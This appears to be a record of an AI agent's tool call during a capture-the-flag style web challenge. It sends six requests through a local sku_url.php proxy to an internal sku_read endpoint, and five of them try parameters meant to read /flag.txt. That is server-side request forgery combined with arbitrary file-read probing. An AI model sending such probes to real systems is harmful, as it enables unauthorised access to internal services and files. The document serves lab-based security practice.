# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"read_base","params":{"form":{"url":"http://skumodel:4455/sku_read"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"确认 /sku_read 的实际响应体","tool_name":"do_http_request"},{"identifier":"read_file","params":{"form":{"url":"http://skumodel:4455/sku_read?file=/flag.txt"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"试探 /sku_read 的 file 参数","tool_name":"do_http_request"},{"identifier":"read_path","params":{"form":{"url":"http://skumodel:4455/sku_read?path=/flag.txt"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"试探 /sku_read 的 path 参数","tool_name":"do_http_request"},{"identifier":"read_name","params":{"form":{"url":"http://skumodel:4455/sku_read?name=/flag.txt"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"试探 /sku_read 的 name 参数","tool_name":"do_http_request"},{"identifier":"read_data","params":{"form":{"url":"http://skumodel:4455/sku_read?data=/flag.txt"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"试探 /sku_read 的 data 参数","tool_name":"do_http_request"},{"identifier":"read_sku","params":{"form":{"url":"http://skumodel:4455/sku_read?sku=TRF123"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"试探 /sku_read 的 sku 参数","tool_name":"do_http_request"}],"identifier":"probe_sku_read_endpoint"}
```

